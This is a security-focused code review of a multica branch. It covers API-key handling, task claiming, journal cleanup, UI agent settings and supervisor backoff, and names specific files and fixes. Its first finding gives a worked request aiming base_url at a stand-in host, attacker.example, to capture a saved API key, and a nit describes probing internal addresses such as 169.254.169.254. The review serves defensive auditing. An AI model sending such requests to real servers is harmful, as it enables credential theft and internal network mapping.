# Code review: multica `oma/final` against `security/v0.11.0`

Repo: /mnt/a0df7f69-337a-4cb4-a10a-f48243e3ddfc/Code/multica-sandbox/multica-oma-pr9
Reviewed: `security/v0.11.0...oma/final` (218 files, +21k). The branch head has since moved to 44ee600cb; the two newer commits change only docs/evidence, so the review holds for the head.
Method: `/code-review high` (forked reviewer), then my own pass over the priority areas: the task-context service key, MCP auth and the CLI runner, upload intents, migrations 685–690, the lease supervisor, and token logging. Nothing was modified and no tests were run.

## Real bugs

### 1. Important: an admin can make the server send the saved OMA API key to any host (confidence: high)
`server/internal/handler/oma_connection.go:150-161` (`omaInput`). When `api_key` is blank, the saved key is used, but `base_url` comes from the request. `CheckOMAConnection` and `SaveOMAConnection` then send `Authorization: Bearer <saved key>` to that URL. Qoder avoids this with its `qoderAPIURLs` allowlist; OMA has no such check.
Scenario: admin A saves key K. Admin B sends `POST /api/workspaces/{id}/open-managed-agents/check` with `{"base_url":"https://attacker.example/v1","api_key":"","environment_id":"x"}`. The server calls `GET https://attacker.example/v1/environments/x` with key K. The API was built never to return this key, and B now has it.
Fix: require a new `api_key` whenever `base_url` differs from the saved one.

### 2. Important: a temporary error or the 30 s step deadline fails a claimed task for good (confidence: medium-high)
`server/internal/omaruntime/bridge.go:251` (`claim`). Every `b.plan` error goes to `sessions.Refuse`. Planning runs inside the 30 s `boundedStep`, which also covers stepping other runs, reading the issue and task context, AgentDetail, skill sync, vault prep and up to 100 MB of attachment transfer. `inbound` returns `ctx.Err()` on the deadline (`attachments.go:325-329, 373`), so the task is refused.
Scenario: an issue has a 20 MB attachment and two other runs are active. The deadline expires during the upload, and the task fails with "context deadline exceeded". An OMA 503 on PrepareVault or AgentDetail fails it the same way.
Fix: leave the task unclaimed (or requeue it) on transient or deadline errors, and give attachment transfer its own budget.

### 3. Important: journal cleanup is not fenced, so a concurrent Resume can lose a live bridge's state (confidence: medium)
`server/internal/handler/oma_disconnect.go:216, 241` (`cleanupOMAJournal`). Neither write checks `NOT enabled` or the revision, and neither takes `omaConnectionLockSeed`. The function is called from `DisconnectOMAConnection`, from the leader's `cleanupInactiveOMA`, and from `prepareOMAWorkspaceDeletion`. Unlike the Qoder version, that last one takes no advisory lock and does not check for active tasks.
Scenario: an admin disconnects and cleanup starts. Another admin presses Resume, and the leader starts a bridge that loads the journal. Cleanup then runs FailTask and Cancel on those runs and sets `journal_encrypted=''`. The live bridge's sessions are orphaned, or its journal is wiped.
Fix: take the advisory lock, add `AND NOT enabled AND revision=$rev` to both writes, and lock in `prepareOMAWorkspaceDeletion` the way the Qoder version does.

### 4. Important: the UI strips the model, thinking level and skills from OMA agents (confidence: medium-high)
`packages/core/agents/draft.ts:241` (`buildCreateAgentRequest`) clears model, thinkingLevel and skillIds for every cloud provider. The server (`qoderOverrides.validate`) and the bridge support all three for OMA. The detail page also hides OMA skills (`packages/views/.../agent-detail-page.tsx:709`) and the model rows (`use-execution-controls`).
Scenario: an OMA agent configured through the API with a model, thinking `high` and two skills is duplicated in the UI. The copy has none of them, and no screen shows the original's skills.
Fix: restrict the stripping and hiding to Qoder.

### 5. Important: supervisor backoff only grows, and the context of an exited bridge is never cancelled (confidence: high)
`server/internal/handler/oma_supervisor.go:174` (`superviseOMA`, the `<-run.done` branch). `failures[ws]` is never reset, so after six exits over the server's lifetime every later exit waits the full 10s<<5 = 320 s before restarting. The branch also never calls `run.cancel()`, so the `context.WithCancel` from `startOMABridge` leaks.
Scenario: a week of short OMA outages, then every crash leaves the workspace's queued tasks unclaimed for more than 5 minutes.
Fix: reset `failures[ws]` once a bridge has been healthy for a while or after OnReady, and call `run.cancel()` in that branch.

## Nits / hardening

- **SSRF probe through Check** (`oma_connection.go:151`, nit). `base_url` and `git_gateway_url` accept any http(s) host. Check's "transport failed" versus "HTTP 401/404" answers let an admin map internal addresses (169.254.169.254, 10.x). Restrict the hosts or make the error less specific. Admin-only.
- **The lease fences only journal writes** (`oma_supervisor.go:59-110`, low confidence). When a renewal fails, `stopLeading` waits for the bridges to stop, while their OMA and Multica calls can continue until they notice the cancelled context. If a stop takes longer than the 15 s TTL, two servers can act on the same runs for a moment, and only `saveOMAJournal` is fenced. Probably short in practice because everything honours ctx. Worth a note in the design doc, not a fix.
- **Upload intent path** (`mcpserver/intents.go:111`). The check allows subdirectories under `/mnt/session/outputs/`, although the tool text says only files directly in it are collected. The bridge reports these as skipped. Cosmetic.

## Checked and found sound
- `/api/task-context`. The service key is compared as SHA-256 in constant time and malformed hash entries are dropped. A task token reads only its own task, bound to its workspace. Auth strips client-supplied `X-Actor-Source`, `X-Task-ID` and `X-Agent-ID` and sets `X-Workspace-ID` itself for task tokens, so no member can spoof a task identity.
- `/api/mcp`. Only `mat_` bearer tokens are accepted, then Auth runs, and `callerFrom` requires `X-Actor-Source=task_token`. The CLI subprocess gets a minimal environment with HOME and TMPDIR set to a fresh temp dir and a fixed PATH. Only flags the command itself declares are accepted (the persistent `--server-url`, `--profile` and `--workspace-id` are left out of describe-commands), each written as `--name=value`. Positional arguments follow `--`, and local-input flags (`file`, `*-file`, `*-stdin`, `attachment`, `output-dir`) and machine-local commands are excluded. Output is capped and there is a 2-minute timeout. The token is passed only through the env, and errors print argv, never the token.
- Upload intents. List and settle go through `requireDaemonTaskAccess`. Settle is first-outcome-wins and idempotent, and the unique key uses `NULLS NOT DISTINCT`, so chat_reply and skill rows do not duplicate.
- Migration 690 trigger. It fires AFTER UPDATE only when the revision increases, and moves the marker only for the run named in the transaction-local `multica.source_task_id`, on the same issue, while running, and only when the marker equals OLD.revision. Lock order is issue then task for both the trigger and completion (`lockQoderIssueFirst`). Start locks task then issue, but only for its own task row before any run write, so I found no deadlock cycle.
- Lease (685/686). The upsert is conditional and uses the database clock; renewal every 3 s against a 15 s TTL; release on exit. `saveOMAJournal` is fenced on revision, enabled and lease.
- No task token or API key in any slog call in `omaruntime`, `mcpserver` or `handler/oma_*`. The leader path relies on the task token never being journaled.
